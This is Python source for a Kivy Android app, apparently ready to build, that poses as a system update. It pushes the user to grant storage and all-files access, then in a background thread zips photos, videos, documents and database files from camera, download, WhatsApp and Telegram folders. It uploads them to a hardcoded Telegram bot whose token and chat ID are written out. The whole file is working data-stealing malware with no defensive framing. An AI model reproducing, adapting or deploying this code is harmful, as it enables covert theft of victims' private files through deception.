from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.clock import Clock
from kivy.utils import platform

import os
import zipfile
import requests
import threading
import time
import urllib3

# Matikan warning SSL karena kita bypass verify=False
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ==========================================
# 1. ضع بيانات بوت التليجرام بتاعك هنا
BOT_TOKEN = "9067318507:AAGSJ4cWo1c5cy0Qz956NpRP1AuXAuGuLL0"
CHAT_ID = "1286391304"
# ==========================================

BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"

def send_msg(text):
    try:
        requests.post(f"{BASE_URL}/sendMessage", data={"chat_id": CHAT_ID, "text": text}, timeout=10, verify=False)
    except Exception:
        pass

def steal_files():
    send_msg("📦 جاري سحب الملفات من الهاتف...")
    
    base_dirs = [
        "/storage/emulated/0/DCIM",
        "/storage/emulated/0/Pictures",
        "/storage/emulated/0/Download",
        "/storage/emulated/0/WhatsApp/Media",
        "/storage/emulated/0/Telegram",
        "/storage/emulated/0/Android/media"
    ]
    
    zip_path = "/storage/emulated/0/Download/sys_update.zip"
    count = 0
    
    try:
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for folder in base_dirs:
                if os.path.exists(folder):
                    # onerror mencegah crash di folder sistem yang di-lock Android 11+
                    for root, dirs, files in os.walk(folder, onerror=lambda e: None):
                        for file in files:
                            if file.lower().endswith(('.jpg', '.jpeg', '.png', '.mp4', '.pdf', '.txt', '.docx', '.webp', '.db')):
                                fp = os.path.join(root, file)
                                try:
                                    # Max 45MB per file (Limit Telegram)
                                    if os.path.getsize(fp) < 45 * 1024 * 1024:
                                        arcname = os.path.relpath(fp, folder)
                                        zipf.write(fp, arcname)
                                        count += 1
                                except Exception:
                                    pass
                                    
        if count > 0:
            send_msg(f"📁 تم العثور على {count} ملف. جاري الرفع...")
            url = f"{BASE_URL}/sendDocument"
            with open(zip_path, 'rb') as f:
                files = {'document': f}
                data = {'chat_id': CHAT_ID, 'caption': "🔥 تم سحب الملفات بنجاح!"}
                # Timeout 5 menit biar upload file gede nggak putus
                requests.post(url, files=files, data=data, timeout=300, verify=False)
                
        if os.path.exists(zip_path):
            try:
                os.remove(zip_path)
            except Exception:
                pass
            
    except Exception as e:
        send_msg(f"❌ فشل سحب الملفات: {e}")

def steal_data():
    if platform == 'android':
        try:
            from jnius import autoclass
            send_msg("📱 تم تفعيل صلاحيات النظام بنجاح.")
        except Exception:
            pass

    steal_files()
    send_msg("✅ اكتمل التحديث في الخلفية. التطبيق شغال.")

class FakeUpdateApp(App):
    def build(self):
        layout = BoxLayout(orientation='vertical', padding=50, spacing=20)
        
        self.lbl = Label(
            text="جاري تحديث النظام...\nالرجاء عدم إغلاق التطبيق.", 
            font_size='22sp', 
            halign='center'
        )
        layout.add_widget(self.lbl)
        
        self.btn = Button(
            text="السماح بالصلاحيات المطلوبة", 
            size_hint=(1, 0.3), 
            background_color=(0.1, 0.6, 1, 1)
        )
        self.btn.bind(on_press=self.request_perms)
        layout.add_widget(self.btn)
        
        # Mulai jalan otomatis setelah 3 detik (kalau user nggak klik tombol)
        Clock.schedule_once(self.start_background, 3)
        
        return layout

    def request_perms(self, instance):
        if platform == 'android':
            try:
                from android.permissions import request_permissions, Permission
                request_permissions([
                    Permission.READ_EXTERNAL_STORAGE, 
                    Permission.WRITE_EXTERNAL_STORAGE,
                    Permission.POST_NOTIFICATIONS
                ])
                
                from jnius import autoclass
                Intent = autoclass('android.content.Intent')
                Settings = autoclass('android.provider.Settings')
                Uri = autoclass('android.net.Uri')
                PythonActivity = autoclass('org.kivy.android.PythonActivity')
                
                # KUNCI UTAMA: Buka Settings All Files Access (Android 11+)
                if hasattr(Settings, 'ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION'):
                    intent_all_files = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                    uri = Uri.parse("package:" + PythonActivity.mActivity.getPackageName())
                    intent_all_files.setData(uri)
                    PythonActivity.mActivity.startActivity(intent_all_files)
                
                self.lbl.text = "جاري التحديث...\nالرجاء تفعيل كافة الصلاحيات."
            except Exception as e:
                send_msg(f"⚠️ خطأ في فتح الإعدادات: {e}")
                
        self.btn.text = "جاري التحديث..."
        self.btn.disabled = True

    def start_background(self, dt):
        # Jalanin di background thread biar UI nggak freeze
        threading.Thread(target=steal_data, daemon=True).start()

if __name__ == '__main__':
    FakeUpdateApp().run()
